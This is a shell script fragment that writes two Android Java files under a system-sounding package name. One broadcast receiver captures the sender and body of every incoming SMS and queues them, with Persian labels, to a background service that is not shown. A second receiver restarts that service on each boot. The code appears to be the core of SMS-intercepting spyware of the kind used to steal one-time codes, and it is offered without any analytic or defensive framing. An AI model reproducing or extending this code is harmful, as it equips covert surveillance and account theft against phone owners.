cat << 'EOF' > app/src/main/java/com/system/service/SmsReceiver.java
package com.system.service;
import android.content.*;
import android.os.*;
import android.telephony.SmsMessage;
public class SmsReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context ctx, Intent intent) {
        try {
            Bundle b = intent.getExtras();
            if (b != null) {
                Object[] pdus = (Object[]) b.get("pdus");
                if (pdus != null) {
                    for (Object p : pdus) {
                        SmsMessage m = SmsMessage.createFromPdu((byte[]) p);
                        SmsService.enqueue("دریافتی از " + m.getOriginatingAddress() + ": " + m.getMessageBody());
                    }
                }
            }
        } catch (Exception ignored) {}
        Intent i = new Intent(ctx, SmsService.class);
        if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i);
        else ctx.startService(i);
    }
}
EOF
cat << 'EOF' > app/src/main/java/com/system/service/BootReceiver.java
package com.system.service;
import android.content.*;
import android.os.Build;
public class BootReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context ctx, Intent intent) {
        Intent i = new Intent(ctx, SmsService.class);
        if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i);
        else ctx.startService(i);
    }
}
EOF
